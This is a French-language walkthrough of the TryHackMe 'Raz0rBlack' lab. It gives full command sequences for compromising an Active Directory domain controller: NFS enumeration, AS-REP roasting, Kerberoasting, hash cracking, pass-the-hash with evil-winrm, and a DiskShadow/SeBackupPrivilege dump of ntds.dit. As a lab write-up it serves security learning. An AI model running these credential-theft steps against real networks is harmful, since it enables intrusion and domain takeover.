# Raz0rBlack — TryHackMe Writeup

**Plateforme :** TryHackMe  
**Room :** [Raz0rBlack](https://tryhackme.com/room/raz0rblack)  
**Difficulté :** Hard  
**OS :** Windows (Active Directory — Domain Controller)  
**Domaine :** `raz0rblack.thm` / DC : `HAVEN-DC`  
**Tags :** `NFS` `Kerberos` `ASREPRoast` `Kerberoasting` `SMB` `SeBackupPrivilege` `DiskShadow` `ntds.dit` `Pass-the-Hash` `Evil-WinRM`

---

## Kill Chain

| Etape | Technique | Outil |
|---|---|---|
| Recon | Scan Nmap + RPCbind/NFS | `nmap`, `showmount` |
| Enum utilisateurs | Fichier XLSX via NFS | `mount`, Excel |
| Generation wordlist | Conversion noms vers usernames AD | `ADGenerator.py` |
| Validation Kerberos | Enumeration via Pre-Auth | `kerbrute` |
| ASREPRoasting | Hash TGT pour `twilliams` | `GetNPUsers.py` |
| Crack hash #1 | KRB5 AS-REP etype 23 | `hashcat -m 18200` |
| Enum SMB | Reset password `sbradley` | `smbpasswd`, `crackmapexec` |
| Recuperation ntds.dit | ZIP chiffre dans share `trash` | `fcrackzip`, `secretsdump.py` |
| Pass-the-Hash | Connexion WinRM en `lvetrova` | `evil-winrm` |
| Kerberoasting | Hash TGS pour `xyan1d3` | `GetUserSPNs.py` |
| Crack hash #2 | KRB5 TGS etype 23 | `hashcat -m 13100` |
| PrivEsc | SeBackupPrivilege + DiskShadow | `diskshadow`, `robocopy` |
| Root | Dump ntds.dit + hash Admin | `secretsdump.py`, `evil-winrm` |

---

## Phase 1 — Reconnaissance (Nmap)

```bash
export IP=<TARGET_IP>
echo "$IP raz0rblack.thm" >> /etc/hosts

nmap -sV -sC -p- -T4 $IP
```

**Ports cles :**
- `53` DNS
- `88` Kerberos
- `111 / 2049` RPCbind / **NFS** (point d entree)
- `139 / 445` SMB
- `389 / 636` LDAP (AD)
- `3389` RDP (revele `raz0rblack.thm` via rdp-ntlm-info)
- `5985 / 47001` WinRM

---

## Phase 2 — Enumeration NFS + Fichier XLSX

```bash
# Lister les partages NFS
sudo showmount -e $IP
# Export list: /users (everyone)

# Monter le partage
mkdir /tmp/nfs_mount
sudo mount -t nfs $IP:/users /tmp/nfs_mount
ls -la /tmp/nfs_mount
# employee_status.xlsx
# sbradley.txt  <- Flag #1 (Steven Bradley)
```

> Flag sbradley.txt recupere directement via NFS.

Ouvrir `employee_status.xlsx` — liste des membres avec roles.  
L utilisateur **lvetrova** est identifie comme **AD Admin**.  
Convention de nommage : `[1ere_lettre_prenom][nom]` Ex: `twilliams`, `lvetrova`, `sbradley`, `xyan1d3`

```bash
# Generer la wordlist AD depuis les noms du fichier Excel
python3 /opt/generate-ad-username/ADGenerator.py user_file.txt > users.txt
```

---

## Phase 3 — Kerberos + ASREPRoasting

### Validation des usernames

```bash
kerbrute userenum --dc $IP -d raz0rblack.thm users.txt
# [+] VALID USERNAME: lvetrova@raz0rblack.thm
# [+] VALID USERNAME: twilliams@raz0rblack.thm
# [+] VALID USERNAME: sbradley@raz0rblack.thm
```

### ASREPRoast — Hash TGT de twilliams

```bash
impacket-GetNPUsers raz0rblack.thm/ -usersfile users.txt -dc-ip $IP -no-pass -request -outputfile asrep_hashes.txt
# twilliams a DONT_REQUIRE_PREAUTH -> hash recupere
```

### Crack

```bash
hashcat -a 0 -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt
# OU
john --wordlist=/usr/share/wordlists/rockyou.txt asrep_hashes.txt
```

> Mot de passe twilliams : `roastpotatoes`

---

## Phase 4 — SMB + Pivot sbradley + Extraction ntds.dit

### Enumeration SMB + Reset du mot de passe sbradley

```bash
smbmap -H $IP -u twilliams -p roastpotatoes
# trash -> NO ACCESS avec twilliams

# RID Brute pour enumerer tous les comptes
crackmapexec smb $IP -u twilliams -p roastpotatoes --rid-brute
# sbradley -> STATUS_PASSWORD_MUST_CHANGE

# Changer le mot de passe de sbradley
smbpasswd -r $IP -U sbradley
# Ancien mdp: roastpotatoes | Nouveau mdp: [au choix]
```

### Acces au share trash + download

```bash
smbmap -H $IP -u sbradley -p <nouveau_mdp>
# trash -> READ ONLY

smbclient //$IP/trash -U sbradley
# smb: > get chat_log_20210222143423.txt
# smb: > get experiment_gone_wrong.zip
# smb: > get sbradley.txt
```

> Le chat_log mentionne CVE-2020-1472 (ZeroLogon) et un export de ntds.dit + SYSTEM dans le ZIP.

### Cracker le ZIP chiffre

```bash
fcrackzip -u -D -p /usr/share/wordlists/rockyou.txt experiment_gone_wrong.zip
# PASSWORD FOUND: electro[REDACTED]

unzip experiment_gone_wrong.zip
# ntds.dit + system.hive
```

### Extraire les hashes

```bash
impacket-secretsdump -system system.hive -ntds ntds.dit LOCAL -outputfile domain_hashes
cat domain_hashes.ntds | cut -d ':' -f 4 > userhashes.txt

# Identifier le hash de lvetrova
crackmapexec smb $IP -u lvetrova -H userhashes.txt
# [+] lvetrova : f220d3988deb[REDACTED]
```

---

## Phase 5 — Acces lvetrova (Pass-the-Hash) + Kerberoasting

### Connexion WinRM

```bash
evil-winrm -u lvetrova -H f220d3988deb[REDACTED] -i $IP
```

### Flag lvetrova (PSCredential XML)

```powershell
$cred = Import-CliXml -Path lvetrova.xml
$cred.GetNetworkCredential().Password
```

> Flag lvetrova recupere depuis `lvetrova.xml`

### Kerberoasting — Hash TGS de xyan1d3

```bash
impacket-GetUserSPNs raz0rblack.thm/lvetrova -hashes :<HASH_LVETROVA> -dc-ip $IP -request
# Hash TGS de xyan1d3 recupere

hashcat -a 0 -m 13100 tgs_hash.txt /usr/share/wordlists/rockyou.txt
```

### Connexion WinRM + Flag xyan1d3

```bash
evil-winrm -u xyan1d3 -p <password_cracke> -i $IP
```

```powershell
$cred = Import-CliXml -Path xyan1d3.xml
$cred.GetNetworkCredential().Password
```

> Flag xyan1d3 recupere depuis `xyan1d3.xml`

---

## Phase 6 — Privilege Escalation (SeBackupPrivilege + DiskShadow)

`xyan1d3` est membre du groupe **Backup Operators** avec `SeBackupPrivilege` + `SeRestorePrivilege`.

### Creer le script DiskShadow (.dsh) sur Kali

```bash
cat > viper.dsh << 'EOF'
set context persistent nowriters
add volume c: alias viper
create
expose %viper% x:
EOF

# Convertir en format DOS (OBLIGATOIRE)
unix2dos viper.dsh
```

### Execution sur la cible (via evil-winrm)

```powershell
# Creer le repertoire de travail
mkdir C:\Temp

# Uploader le script
upload viper.dsh

# Creer le shadow copy et exposer le volume en x:
diskshadow /s viper.dsh

# Copier ntds.dit depuis le shadow copy
robocopy /b x:\windows\ntds . ntds.dit

# Sauvegarder la ruche SYSTEM
reg save hklm\system C:\Temp\system

# Telecharger les fichiers
download ntds.dit
download system
```

### Extraire les hashes depuis le ntds.dit

```bash
impacket-secretsdump -ntds ntds.dit -system system LOCAL
# Administrator:500:aad3b435b51404eeaad3b435b51404ee:<HASH>:::
```

---

## Phase 7 — Domain Admin (Pass-the-Hash)

```bash
evil-winrm -u administrator -H <HASH_ADMIN> -i $IP
```

### Flag root.xml (encode en Hex)

```powershell
type C:\Users\Administrator\Desktop\root.xml
# Contenu encode en HEX -> decoder avec CyberChef (From Hex)
```

> Flag root decode via CyberChef `From Hex`

---

## Flags Bonus

### Flag Tyson (twilliams)

```powershell
# Chercher dans le dossier de twilliams (accessible en admin)
type "C:\Users\twilliams\Desktop\definitely_[...redacted...]_not_a_flag.exe"
# Le fichier .exe contient le flag en clair
```

### Top Secret

```powershell
ls "C:\Program Files\Top Secret"
download top_secret.png
```

> L image revele le top secret : la commande complete pour quitter VIM

---

## Methode Alternative — SeBackupPrivilege via DLLs

Si `diskshadow` est bloque par AV, utiliser les DLLs de backup :

```powershell
upload SeBackupPrivilegeUtils.dll
upload SeBackupPrivilegeCmdLets.dll
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
Copy-FileSeBackupPrivilege x:\windows\ntds\ntds.dit C:\Temp\ntds.dit -Overwrite
```

---

## Recap des Flags

| Utilisateur | Methode de recuperation |
|---|---|
| `sbradley` (Steven) | NFS `/users/sbradley.txt` |
| `twilliams` (Tyson) | `.exe` dans le desktop (acces admin) |
| `lvetrova` (Ljudmila) | PSCredential XML dechiffre (Pass-the-Hash) |
| `xyan1d3` | PSCredential XML dechiffre (Kerberoasting) |
| `Administrator` | root.xml decode Hex (DiskShadow + ntds.dit) |
| Top Secret | Image dans Program Files -> quitter VIM |

---

## References

- https://infosecwriteups.com/thm-raz0rblack-b368631c38a5
- https://viperone.gitbook.io/pentest-everything/writeups/tryhackme/windows/razorblack
- https://systemweakness.com/raz0rblack-tryhackme-walkthrough-75a810dc0641
- https://medium.com/r3d-buck3t/windows-privesc-with-sebackupprivilege-65d2cd1eb960

---

*Writeup genere le 05/05/2026*
